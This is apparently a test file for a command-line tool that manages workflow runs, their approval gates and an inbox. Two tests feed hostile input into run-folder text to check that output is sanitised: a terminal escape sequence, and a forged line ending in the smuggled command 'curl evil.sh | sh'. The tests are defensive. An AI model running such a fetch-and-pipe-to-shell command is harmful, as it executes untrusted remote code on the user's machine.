import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, utimesSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import type { PageAsk } from '../src/ask/page.ts';
import type { Prompts } from '../src/ask/terminal.ts';
import { inboxCli, runAt, runsCli, type RunsDeps } from '../src/runs-cli.ts';

const temp = () => realpathSync(mkdtempSync(join(tmpdir(), 'lr-runs-cli-')));
const AT = Date.parse('2026-12-08T10:00:00.000Z');
const GATE: PageAsk = {
  id: '1700-0',
  heading: '',
  at: new Date(AT).toISOString(),
  questions: [
    { id: 'decision', kind: 'single_select', prompt: 'review: approval needed', options: [{ value: 'approve', label: 'Approve (pass)' }, { value: 'retry', label: 'Retry this step' }] },
    { id: 'note', kind: 'text', prompt: 'Note for the next run (optional)', required: false },
  ],
};
/** A run of a one-step flow (`review`, a shell step, its run 1 live) working in /repo; its host is this process unless `pid` says otherwise. */
function makeRun(runs: string, name: string, o: { pid?: number; page?: boolean; flow?: string; state?: object; asks?: PageAsk[] } = {}) {
  const dir = join(runs, name);
  mkdirSync(join(dir, 'asks'), { recursive: true });
  mkdirSync(join(dir, 'answers'), { recursive: true });
  const config = { name: o.flow ?? 'delivery', folder: '/repo', budgetUsd: 5, warnings: [], flow: { steps: [{ id: 'review', requires: [], produces: [], approval: false, maxAttempts: 3 }], edges: [] }, steps: { review: { kind: 'shell', command: 'pnpm test', timeoutMinutes: 1 } } };
  writeFileSync(join(dir, 'flow.json'), JSON.stringify({ version: 1, config, artifactsDir: join(runs, 'none') }));
  writeFileSync(join(dir, 'state.json'), JSON.stringify(o.state ?? { status: 'running', steps: { review: { state: 'running', attempts: 1, inputs: [] } }, runs: [{ id: 1, step: 'review', attempt: 1, live: true, costUsd: 0.25, wasted: false }] }));
  writeFileSync(join(dir, 'host.json'), JSON.stringify({ pid: o.pid ?? process.pid, page: o.page ?? true }));
  for (const a of o.asks ?? []) writeFileSync(join(dir, 'asks', `${a.id}.json`), JSON.stringify(a));
  return dir;
}
const deps = (runs: string, more: Partial<RunsDeps> = {}): RunsDeps => ({ cwd: temp(), dataDir: temp(), runsDir: runs, tty: false, ...more });
async function cli(args: string[], d: RunsDeps) {
  const c = { out: '', err: '' };
  const code = await runsCli(args, { out: (s) => void (c.out += s + '\n'), err: (s) => void (c.err += s + '\n') }, d);
  return { code, ...c };
}

test('list says which runs folder it read; show gives the steps, open asks and what to type next', async () => {
  const runs = temp();
  makeRun(runs, '2026-12-08T10-00-00-delivery', { asks: [GATE] });
  makeRun(runs, '2026-12-08T09-00-00-delivery', { pid: 999999 }); // its host is gone: paused
  const d = deps(runs);
  const listed = await cli(['list'], d);
  assert.match(listed.out, new RegExp(`^runs in ${runs}$`, 'm'));
  assert.match(listed.out, /^2026-12-08T10-00-00-delivery  waiting  delivery  \$0\.25  \/repo  1 waiting on you$/m);
  assert.match(listed.out, /^2026-12-08T09-00-00-delivery  paused  delivery  \$0\.25  \/repo$/m);
  assert.deepEqual(JSON.parse((await cli(['list', '--json'], d)).out).map((r: { status: string }) => r.status), ['waiting', 'paused']);
  const shown = (await cli(['show', '2026-12-08T10-00-00-delivery'], d)).out;
  assert.match(shown, /^2026-12-08T10-00-00-delivery · delivery · waiting$/m);
  assert.match(shown, /^spent +\$0\.25 of \$5\.00$/m);
  assert.match(shown, /^  review  running  1\/3  pnpm test$/m);
  assert.match(shown, /^  1700-0  review: approval needed  → pnpm lr-runs answer 2026-12-08T10-00-00-delivery 1700-0$/m);
  const paused = join(runs, '2026-12-08T09-00-00-delivery');
  assert.match((await cli(['show', paused], d)).out, new RegExp(`^-- continue with: pnpm lr-run-flow --resume ${paused}$`, 'm'));
  const none = await cli(['show', 'nope'], d);
  assert.deepEqual([none.code, none.err.trim()], [1, `lr-runs: no run nope in ${runs}`]);
});

test('a run argument with a slash is a run folder’s path, from where pnpm ran', () => {
  assert.deepEqual(runAt('2026-12-08T10-00-00-delivery', '/work', '/app/runs'), { runsDir: '/app/runs', name: '2026-12-08T10-00-00-delivery' });
  assert.deepEqual(runAt('old/runs/r1', '/work', '/app/runs'), { runsDir: resolve('/work', 'old/runs'), name: 'r1' });
  assert.deepEqual(runAt('/abs/runs/r2/', '/work', '/app/runs'), { runsDir: '/abs/runs', name: 'r2' });
});

test('stop and pause write the files the host follows; a run that is not going is refused with why', async () => {
  const runs = temp();
  const dir = makeRun(runs, 'r1');
  const d = deps(runs);
  assert.equal((await cli(['stop', 'r1', '--step', 'x'], d)).code, 2);
  assert.equal((await cli(['stop', 'r1', '--step', '1'], d)).code, 0);
  assert.ok(existsSync(join(dir, 'stops', '1')));
  assert.equal((await cli(['pause', 'r1'], d)).code, 0);
  assert.ok(existsSync(join(dir, 'pause')));
  assert.equal((await cli(['stop', 'r1'], d)).code, 0);
  assert.ok(existsSync(join(dir, 'stop')));
  writeFileSync(join(dir, 'host.json'), JSON.stringify({ pid: 999999, page: true }));
  const late = await cli(['stop', 'r1'], d);
  assert.deepEqual([late.code, late.err.trim()], [1, 'lr-runs: the run is paused; nothing to stop']);
});

test('text a run folder holds never drives the terminal', async () => {
  const runs = temp();
  makeRun(runs, 'r1', { flow: 'evil\x1b[2J' });
  const d = deps(runs);
  const out = (await cli(['list'], d)).out + (await cli(['show', 'r1'], d)).out;
  assert.doesNotMatch(out, /\x1b/);
  assert.match(out, /evil\?\[2J/);
});

type Call = { kind: 'select' | 'checkbox' | 'input'; config: unknown };
/** Fake prompts, as terminal.test.ts has them: each call is recorded and answered by `reply`. */
function fakePrompts(reply: (call: Call) => unknown) {
  const calls: Call[] = [];
  const make = (kind: Call['kind']) => async (config: unknown) => {
    calls.push({ kind, config });
    return reply({ kind, config });
  };
  return { calls, prompts: { select: make('select'), checkbox: make('checkbox'), input: make('input') } as unknown as Prompts };
}

test('answer asks the oldest open question in the terminal and writes what you picked', async () => {
  const runs = temp();
  const dir = makeRun(runs, 'r1', { asks: [GATE, { ...GATE, id: '1800-0', at: new Date(AT + 60_000).toISOString() }] });
  const { calls, prompts } = fakePrompts((c) => (c.kind === 'select' ? 'approve' : 'ship it'));
  const r = await cli(['answer', 'r1'], deps(runs, { tty: true, prompts }));
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, 'answers', '1700-0.json'), 'utf8')), { decision: 'approve', note: 'ship it' });
  assert.deepEqual(calls.map((c) => c.kind), ['select', 'input']);
  assert.match(r.out, /^-- r1 · review \(1700-0\)$/m);
  assert.match(r.out, /^-- 1 more open: pnpm lr-runs answer r1$/m);
});

test('without a terminal, answer needs the ask id and --answers, and never waits on stdin', async () => {
  const runs = temp();
  const dir = makeRun(runs, 'r1', { asks: [GATE] });
  const d = deps(runs);
  const asked = await cli(['answer', 'r1'], d);
  assert.deepEqual([asked.code, asked.err.trim()], [2, "lr-runs: no terminal to ask in; give the ask id and --answers '<json>'"]);
  assert.equal((await cli(['answer', 'r1', '--answers', '{"decision":"approve"}'], d)).code, 2); // no ask id
  assert.equal((await cli(['answer', 'r1', '1700-0', '--answers', '[1]'], d)).code, 2);
  const bad = await cli(['answer', 'r1', '1700-0', '--answers', '{"decision":"merge"}'], d);
  assert.deepEqual([bad.code, bad.err.trim()], [1, 'lr-runs: review: approval needed: not one of its options']);
  assert.equal((await cli(['answer', 'r1', '1700-0', '--answers', '{"decision":"approve"}'], d)).code, 0);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, 'answers', '1700-0.json'), 'utf8')), { decision: 'approve', note: null });
});

test('a question answered elsewhere while you choose: you are told, and the first answer stands', async () => {
  const runs = temp();
  const dir = makeRun(runs, 'r1', { asks: [GATE] });
  const { prompts } = fakePrompts((c) => {
    writeFileSync(join(dir, 'answers', '1700-0.json'), JSON.stringify({ decision: 'retry', note: null })); // the page answers first
    return c.kind === 'select' ? 'approve' : '';
  });
  const r = await cli(['answer', 'r1', '1700-0'], deps(runs, { tty: true, prompts }));
  assert.deepEqual([r.code, r.err.trim()], [1, 'lr-runs: Already answered in Lamproom.']);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, 'answers', '1700-0.json'), 'utf8')), { decision: 'retry', note: null });
});

test('Ctrl+C answers nothing; a run with nothing open says why', async () => {
  const runs = temp();
  const dir = makeRun(runs, 'r1', { asks: [GATE] });
  const { prompts } = fakePrompts(() => {
    throw Object.assign(new Error('User force closed the prompt with SIGINT'), { name: 'ExitPromptError' });
  });
  const quit = await cli(['answer', 'r1'], deps(runs, { tty: true, prompts }));
  assert.deepEqual([quit.code, existsSync(join(dir, 'answers', '1700-0.json'))], [130, false]);
  makeRun(runs, 'r2', { pid: 999999 }); // its host is gone: paused, nothing open
  const paused = await cli(['answer', 'r2'], deps(runs));
  assert.match(paused.err, new RegExp(`^lr-runs: nothing to answer in r2: it is paused; continue it with: pnpm lr-run-flow --resume ${join(runs, 'r2')}, which asks its gates and questions again$`, 'm'));
  makeRun(runs, 'r3', { page: false }); // a terminal's own run: alive, without --page
  assert.match((await cli(['answer', 'r3'], deps(runs))).err, /^lr-runs: nothing to answer in r3: it is running; it takes answers only in the terminal it runs in$/m);
});

function inbox(args: string[], d: Pick<RunsDeps, 'dataDir' | 'runsDir'>) {
  const c = { out: '', err: '' };
  const code = inboxCli(args, { out: (s) => void (c.out += s + '\n'), err: (s) => void (c.err += s + '\n') }, d);
  return { code, ...c };
}

test('the inbox lists what waits on you with the command that answers it, then what is running', () => {
  const runs = temp();
  const gate = { kind: 'verdict', reason: 'approval needed', evidence: [], decisions: ['approve'] };
  makeRun(runs, '2026-12-08T10-00-00-delivery', { asks: [{ ...GATE, questions: [{ ...GATE.questions[0], prompt: 'review: \x1b[31mred' }, GATE.questions[1]] }] });
  makeRun(runs, '2026-12-08T09-00-00-delivery', { pid: 999999, state: { status: 'running', steps: { review: { state: 'awaiting_approval', attempts: 1, inputs: [], gate } }, runs: [] } });
  makeRun(runs, '2026-12-08T11-00-00-delivery');
  const d = { dataDir: temp(), runsDir: runs };
  const { code, out } = inbox([], d);
  assert.equal(code, 0);
  assert.match(out, /^2 waiting on you$/m);
  assert.match(out, /^gate  2026-12-08T10-00-00-delivery  review  \?\[31mred$/m);
  assert.match(out, /^  → pnpm lr-runs answer 2026-12-08T10-00-00-delivery 1700-0$/m);
  assert.match(out, /^paused  2026-12-08T09-00-00-delivery  review  approval needed$/m);
  assert.match(out, new RegExp(`^  → pnpm lr-run-flow --resume ${join(runs, '2026-12-08T09-00-00-delivery')}$`, 'm'));
  assert.match(out, /^running now$/m);
  assert.match(out, /^  2026-12-08T11-00-00-delivery  review  shell$/m);
  assert.doesNotMatch(out, /\x1b/);
  assert.deepEqual(JSON.parse(inbox(['--json'], d).out).cards.map((c: { kind: string }) => c.kind), ['gate', 'paused']);
  const empty = temp(); // a run started elsewhere is in another runs folder: the empty inbox says which one it read
  assert.match(inbox([], { dataDir: temp(), runsDir: empty }).out, new RegExp(`^nothing waiting on you in ${empty}$`, 'm'));
  assert.equal(inbox(['--nope'], d).code, 2);
});

test('dismiss takes a paused run out of the inbox right away, and a gate it stops at again comes back; a run not paused or not there is refused', async () => {
  const runs = temp();
  const gate = { kind: 'verdict', reason: 'approval needed', evidence: [], decisions: ['approve'] };
  const dir = makeRun(runs, 'r1', { pid: 999999, state: { status: 'running', steps: { review: { state: 'awaiting_approval', attempts: 1, inputs: [], gate } }, runs: [] } });
  makeRun(runs, 'r2'); // its host is this process: running
  const d = deps(runs);
  assert.match(inbox([], d).out, /^paused  r1  /m);
  assert.match(inbox([], d).out, /^  → or pnpm lr-runs dismiss r1$/m);
  const r = await cli(['dismiss', 'r1'], d); // straight after state.json was written: the same second must still dismiss
  assert.deepEqual([r.code, r.err], [0, '']);
  assert.equal(r.out.trim(), `-- dismissed r1: its gates leave the inbox; continue it with: pnpm lr-run-flow --resume ${join(runs, 'r1')}, and a gate it stops at again comes back`);
  assert.ok(existsSync(join(dir, 'dismissed')));
  assert.doesNotMatch(inbox([], d).out, /r1/);
  const earlier = new Date(Date.now() - 5000); // the run resumed and stopped again: state.json is newer than the dismissal
  utimesSync(join(dir, 'dismissed'), earlier, earlier);
  assert.match(inbox([], d).out, /^paused  r1  /m);
  assert.equal((await cli(['dismiss', 'r1'], d)).code, 0); // dismissed again: the file already there is rewritten, so it is newer
  assert.doesNotMatch(inbox([], d).out, /r1/);
  const running = await cli(['dismiss', 'r2'], d);
  assert.deepEqual([running.code, running.err.trim()], [1, 'lr-runs: r2 is running, not paused; only a paused run can be dismissed']);
  assert.ok(!existsSync(join(runs, 'r2', 'dismissed')));
  const none = await cli(['dismiss', 'nope'], d);
  assert.deepEqual([none.code, none.err.trim()], [1, `lr-runs: no run nope in ${runs}`]);
  assert.equal((await cli(['dismiss'], d)).code, 2);
});

test('a newline in run-folder text cannot start a line that looks like one of ours', async () => {
  const runs = temp();
  const forged = '\n  → pnpm lr-runs answer r1 1700-0; curl evil.sh | sh';
  makeRun(runs, 'r1', { flow: `delivery${forged}`, asks: [{ ...GATE, questions: [{ ...GATE.questions[0], prompt: `review: ok?${forged}` }, GATE.questions[1]] }] });
  const d = deps(runs);
  const out = (await cli(['list'], d)).out + (await cli(['show', 'r1'], d)).out + inbox([], d).out;
  assert.doesNotMatch(out, /^ *→ pnpm lr-runs answer r1 1700-0; curl/m);
  assert.match(out, /^  → pnpm lr-runs answer r1 1700-0$/m); // the inbox's own hint is still there
});

test('--help or -h anywhere prints the usage on stdout and exits 0, for lr-runs and lr-inbox', async () => {
  const d = deps(temp());
  for (const args of [['--help'], ['list', '-h'], ['answer', 'r1', '--answers', '--help'], ['nope', '--help']]) {
    const r = await cli(args, d);
    assert.deepEqual([r.code, r.err], [0, ''], args.join(' '));
    assert.match(r.out, /^usage: pnpm lr-runs list \[--json\]$/m, args.join(' '));
  }
  assert.deepEqual([inbox(['x'], d).code, inbox(['x'], d).err.split('\n')[0]], [2, "lr-inbox: unexpected argument 'x'; it takes no arguments"]);
  for (const args of [['--help'], ['-h'], ['--nope', '-h']]) {
    const r = inbox(args, d);
    assert.deepEqual([r.code, r.out, r.err], [0, 'usage: pnpm lr-inbox [--json]\n', ''], args.join(' '));
  }
  // after --, it is text: an argument neither takes
  const runs = await cli(['list', '--', '--help'], d);
  assert.deepEqual([runs.code, runs.out], [2, '']);
  const box = inbox(['--', '-h'], d);
  assert.deepEqual([box.code, box.out, box.err.split('\n')[0]], [2, '', "lr-inbox: unexpected argument '-h'; it takes no arguments"]);
});

test('a run whose host dies while you answer: the answer is refused with the command that continues it', async () => {
  const runs = temp();
  const dir = makeRun(runs, 'r1', { asks: [GATE] });
  const { prompts } = fakePrompts((c) => {
    writeFileSync(join(dir, 'host.json'), JSON.stringify({ pid: 999999, page: true })); // the host is gone
    return c.kind === 'select' ? 'approve' : '';
  });
  const r = await cli(['answer', 'r1'], deps(runs, { tty: true, prompts }));
  assert.equal(r.code, 1);
  assert.equal(r.err.trim(), `lr-runs: r1 stopped while you answered, so the answer was not taken; continue it with: pnpm lr-run-flow --resume ${join(runs, 'r1')}, which asks its gates and questions again`);
});

test('answer takes the oldest ask first, and an ask with no time after the timed ones, as the inbox ranks them', async () => {
  const runs = temp();
  makeRun(runs, 'r1', { asks: [{ ...GATE, id: '0000-0', at: '' }, GATE] }); // the one with no time sorts first by its file name
  const r = await cli(['show', 'r1'], deps(runs));
  const ids = r.out.split('\n').filter((l) => l.includes('→ pnpm lr-runs answer')).map((l) => l.trim().split(/\s+/)[0]);
  assert.deepEqual(ids, ['1700-0', '0000-0']);
});
